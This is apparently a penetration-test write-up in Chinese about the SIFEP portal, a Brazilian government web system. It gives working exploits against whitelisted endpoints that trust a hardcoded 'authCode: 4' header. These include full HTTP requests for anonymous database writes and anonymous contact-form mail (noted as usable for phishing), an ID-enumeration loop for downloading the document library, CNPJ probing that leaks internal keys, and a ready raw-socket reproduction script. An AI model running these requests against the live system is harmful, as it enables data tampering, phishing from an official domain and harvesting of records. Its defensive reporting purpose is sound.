# SIFEP 门户 /sifep-portal/ws/generic/* 未授权写 / 匿名发信 / 文档与 CNPJ 枚举

## 结论

SIFEP 门户（Java/Spring + Hibernate，Angular 前端）把一批业务端点放在鉴权白名单之外。
全部请求**只需要**两个头：

```
authCode: 4
Content-Type: application/json
```

`authCode` 是前端 `main.js` 里硬编码的默认值；服务端对受保护端点把 1..10 全判未授权，
但下列白名单端点完全不校验它，直接进业务后端。

已实证在真实持久化层落库（非桩响应）：

| 端点 | 方法 | 效果 |
|---|---|---|
| `/sifep-portal/ws/generic/cadastrarInformacoesDeUsuarioDownload` | POST | 匿名写入下载登记记录，返回"更新成功" |
| `/sifep-portal/ws/generic/faleConosco` | POST | 匿名发信（站内联系表单提交成功） |
| `/sifep-portal/ws/generic/getFilePublico/{tipo}/{id}` | GET | 匿名按数字 id 枚举/下载文档库 |
| `/sifep-portal/ws/loginPortal/listarDadosCnpj/{cnpj}` | GET | 匿名判定任意 CNPJ 是否登记，并取出内部 proponenteId/ufId/municipioId/abrangenciaId |

对照：`GET /sifep-portal/ws/auth/` 不带 `authCode` → 401 `Não autorizado o código de acesso 0`，
说明鉴权框架存在，上述泄漏属**白名单遗漏**，不是全站无鉴权。

## 前置条件

- 目标 SIFEP 门户 443 可达；环境子域形如 `<env>.cedesrj.mobilidade.<org>`（des/hml/prd）。
- 零账号、零会话、零 Cookie、零 Authorization。
- 必须**原生 socket + TLS 直连**（实测 TLS1.2 / AES256-GCM-SHA384）或
  `curl --resolve <host>:443:<origin_ip>`；走 mitmproxy/httpx/系统代理会拿到 403/502 或假 200，
  这是该类目标的第一误报来源。

## 1) 匿名写：下载登记记录

```http
POST /sifep-portal/ws/generic/cadastrarInformacoesDeUsuarioDownload HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Content-Type: application/json
Connection: close

{"cpfOuCnpj":"00000000000","nomeDaEmpresaOuPrefeituraOuNomeCompleto":"PENTEST-ARTEX","email":"pentest-artex@example.invalid","telefone":0,"nomeDoEdital":"PENTEST","permitirContato":false,"pessoaFisica":true,"numeroDoArquivoEdital":1}
```

```http
HTTP/1.1 200
{"temErro":false,"msgsErro":["Atualização feita com sucesso."],"proponentes":[]}
```

**加强判据（区分真实落库与静态桩）**

1. 把 `nomeDaEmpresaOuPrefeituraOuNomeCompleto` / `email` / `nomeDoEdital` 换成带单引号的形态：

```json
{"cpfOuCnpj":"00000000000","nomeEmpresaOuPrefeituraOuNomeCompleto":"PEN'TEST","email":"pen'test@x.invalid","nomeDoEdital":"PEN'TEST", ...}
```

仍返回 200 + `Atualização feita com sucesso.` → 值进入了持久化流程而不是被静态应答。

2. 删掉必填字段 → 200 但回显内部 ORM 异常：

```
org.hibernate.exception.ConstraintViolationException: could not execute query
```

3. `cpfOuCnpj` 传 `1'` → 400，回显 DTO 全限定类名：

```
br.gov.caixa.sifep.rs.requisicao.CadastrarInformacoesDeUsuarioDownloadDTO
```

DTO 类名与字段清单会一起泄出，可直接用于后续参数 fuzz。

## 2) 匿名发信：faleConosco

```http
POST /sifep-portal/ws/generic/faleConosco HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Content-Type: application/json

{"nome":"PENTEST ARTEX","email":"pentest-artex@example.invalid","telefone":"0000000000","descricao":"Teste autorizado","conteudo":"<p>pentest</p>","orgao":"<ORGAO>","tipo":"duvida","titulo":"PENTEST","arquivos":[]}
```

```http
HTTP/1.1 200
{"temErro":false,"msgsErro":["Leitura feita com sucesso."]}
```

响应文案是 `Leitura`（拉丁语系机器翻译产物），不代表只读——请求体已进后端联系表单，
影响面是可被滥用为来自官方域的垃圾/钓鱼信源（配合 `conteudo` 支持 HTML）。

## 3) 匿名枚举文档库（IDOR）

```http
GET /sifep-portal/ws/generic/getFilePublico/5/3 HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Connection: close
```

```http
HTTP/1.1 200
Content-Length: 953332

{"msg":"data:application/pdf;base64,JVBERi0xLj..."}
```

- 取 `msg` 去掉前缀后 base64 解码即文件。实测该条：714907 字节、50 页 PDF，
  正文为某公开征集公告。
- 批量枚举：`tipo` 1..6 × `id` 0..40，间隔 ≥1s，按响应长度去重；实测命中 24 份
  （PDF/DOCX 混合，最大 953KB）。归档前校验 magic：`%PDF` / `PK\x03\x04`。
- 该端点无需任何 id 所属权证明，属于纯数字 id 遍历。

```python
# 枚举骨架
for tipo in range(1, 7):
    for i in range(0, 41):
        r = req("GET", f"/sifep-portal/ws/generic/getFilePublico/{tipo}/{i}")
        # 解析 HTTP body 的 msg 字段，len>1000 才落盘
```

## 4) 匿名 CNPJ 登记表探测 + 内部主键

```http
GET /sifep-portal/ws/loginPortal/listarDadosCnpj/00360305000104 HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Connection: close
```

- 已登记：200，含 `proponenteId`、`ufId`、`municipioId`、`abrangenciaId`。
- 未登记：200 `{"proponentes":[]}`。
- 两个用途：① 判定某企业是否为平台注册主体（业务侧情报）；
  ② 把 CNPJ 刷成内部自增 id 字典，供其它 IDOR 端点做参数。

## 5) 阴性对照（写报告必须带）

```http
GET /sifep-portal/ws/auth/ HTTP/1.1
```

```http
HTTP/1.1 401
{"temErro":true,"msgsErro":["Não autorizado o código de acesso 0"]}
```

`authCode` 试 1..10 全部 401 → 鉴权框架在岗，说明上面几条是白名单配置遗漏。
另：`POST /ws/generic/edital` 与 `POST /ws/generic/setor` 均 405（这两条只读端点没有写路由），
可用于界定"不是所有 generic 端点都可写"。

## 复现脚本（原生 socket + TLS）

```python
import socket, ssl, json

HOST = "<SIFEP_HOST>"
IP   = "<ORIGIN_IP>"
PORT = 443

def req(method, path, body=None, extra_headers=None):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection((IP, PORT), timeout=20) as s:
        with ctx.wrap_socket(s, server_hostname=HOST) as ts:
            b = json.dumps(body).encode() if body is not None else b""
            lines = [f"{method} {path} HTTP/1.1", f"Host: {HOST}",
                     "authCode: 4", "Content-Type: application/json",
                     f"Content-Length: {len(b)}", "Connection: close"]
            if extra_headers:
                lines += [f"{k}: {v}" for k, v in extra_headers.items()]
            ts.sendall(("\r\n".join(lines) + "\r\n\r\n").encode() + b)
            buf = b""
            while True:
                chunk = ts.recv(65535)
                if not chunk:
                    break
                buf += chunk
            return buf

# 1) 匿名写
print(req("POST", "/sifep-portal/ws/generic/cadastrarInformacoesDeUsuarioDownload", {
    "cpfOuCnpj": "00000000000",
    "nomeDaEmpresaOuPrefeituraOuNomeCompleto": "PENTEST-ARTEX",
    "email": "pentest-artex@example.invalid", "telefone": 0,
    "nomeDoEdital": "PENTEST", "permitirContato": False,
    "pessoaFisica": True, "numeroDoArquivoEdital": 1}).decode("utf-8", "replace"))

# 2) 匿名发信
print(req("POST", "/sifep-portal/ws/generic/faleConosco", {
    "nome": "PENTEST ARTEX", "email": "pentest-artex@example.invalid",
    "telefone": "0000000000", "descricao": "Teste autorizado",
    "conteudo": "<p>pentest</p>", "orgao": "<ORGAO>", "tipo": "duvida",
    "titulo": "PENTEST", "arquivos": []}).decode("utf-8", "replace"))

# 3) 文档下载 / 4) CNPJ
print(req("GET", "/sifep-portal/ws/generic/getFilePublico/5/3")[:400])
print(req("GET", "/sifep-portal/ws/loginPortal/listarDadosCnpj/00360305000104")[:800])
```

## 判据汇总

| 动作 | 成立判据 |
|---|---|
| 匿名写 | 200 且 `temErro:false` + `Atualização feita com sucesso.`；引号变体仍成功；缺字段回显 Hibernate 异常 |
| 匿名发信 | 200 且 `Leitura feita com sucesso.` |
| 文档枚举 | 200 且 body 含 `"msg":"data:<mime>;base64,..."`，解码后 magic 合法 |
| CNPJ 枚举 | 200，已登记有 `proponenteId` 等内部主键，未登记为 `proponentes:[]` |
| 阴性对照 | `/ws/auth/` 无头 → 401 `Não autorizado o código de acesso 0` |

## 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 502 / HTML 错误页 | 走了 mitmproxy/httpx/系统代理 | 原生 socket，或 `curl --noproxy '*' --resolve` 钉源站 |
| 401 `Não autorizado o código de acesso N` | 该端点确实在鉴权保护内，或环境不对 | 换白名单端点；换 env 子域 |
| 405 | 该路径无对应方法路由（edital/setor 的 POST） | 这些只读端点用 GET |
| 200 但 body 是 SPA 首页 HTML | context path 少了 `/sifep-portal` 或被前置回落 | 核对路径前缀 |
| 写接口 200 但疑似桩响应 | 未做加强判据 | 用引号变体或删字段法确认命中真实持久化层 |

## 影响面

- 写动作限于"下载登记 / 联系表单"两类业务表，不等于 getshell；
  但可污染业务数据、伪造来自官方域的通知信。
- 枚举类给出文档面与内部主键，是后续横向 IDOR 的信息基座。
- 与本平台只读泄露类条目互补：本条实证**写/发信动作本身**无需任何认证。